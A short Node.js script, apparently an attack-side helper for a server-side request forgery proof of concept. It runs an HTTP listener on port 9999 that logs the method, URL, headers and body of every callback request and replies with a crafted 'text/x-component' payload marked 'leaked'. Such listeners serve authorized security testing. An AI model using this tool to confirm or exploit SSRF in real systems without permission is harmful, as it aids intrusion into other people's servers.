// SSRF callback listener on :9999
// Logs every incoming request and responds with a minimal x-component payload
const http = require('http');

http.createServer((req, res) => {
  let body = '';
  req.on('data', chunk => { body += chunk; });
  req.on('end', () => {
    console.log('\nSSRF CALLBACK RECEIVED!');
    console.log('  Method:', req.method);
    console.log('  URL:', req.url);
    console.log('  Headers:', JSON.stringify(req.headers, null, 4));
    console.log('  Body:', body);
  });

  res.writeHead(200, { 'Content-Type': 'text/x-component' });
  res.end('0:{"leaked":true}\n');
}).listen(9999, () => {
  console.log('> Listener running on http://localhost:9999');
});
